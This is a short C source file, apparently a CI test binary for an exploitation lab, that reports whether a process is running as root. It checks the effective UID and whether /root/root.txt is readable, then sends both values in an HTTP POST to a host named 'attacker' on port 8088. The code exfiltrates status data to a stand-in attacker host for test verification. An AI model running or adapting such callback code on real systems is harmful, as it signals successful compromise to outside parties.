/*
 * CI-only proof ELF. It reports only effective UID and Root Flag readability.
 * It never reads or exports the Root Flag contents.
 */
#include <stdio.h>
#include <unistd.h>
#include <string.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netdb.h>

int main(void) {
    struct addrinfo hints, *result = NULL;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo("attacker", "8088", &hints, &result) != 0) return 2;
    int fd = socket(result->ai_family, result->ai_socktype, result->ai_protocol);
    if (fd < 0) { freeaddrinfo(result); return 3; }
    if (connect(fd, result->ai_addr, result->ai_addrlen) != 0) {
        close(fd); freeaddrinfo(result); return 4;
    }
    freeaddrinfo(result);
    char body[128];
    int body_len = snprintf(body, sizeof(body), "uid=%ld&readable=%d",
        (long)geteuid(), access("/root/root.txt", R_OK) == 0 ? 1 : 0);
    char request[384];
    int request_len = snprintf(request, sizeof(request),
        "POST /root-proof HTTP/1.0\r\nHost: attacker\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: %d\r\nConnection: close\r\n\r\n%s",
        body_len, body);
    if (body_len <= 0 || request_len <= 0 ||
        write(fd, request, (size_t)request_len) != request_len) {
        close(fd); return 5;
    }
    close(fd);
    return 0;
}
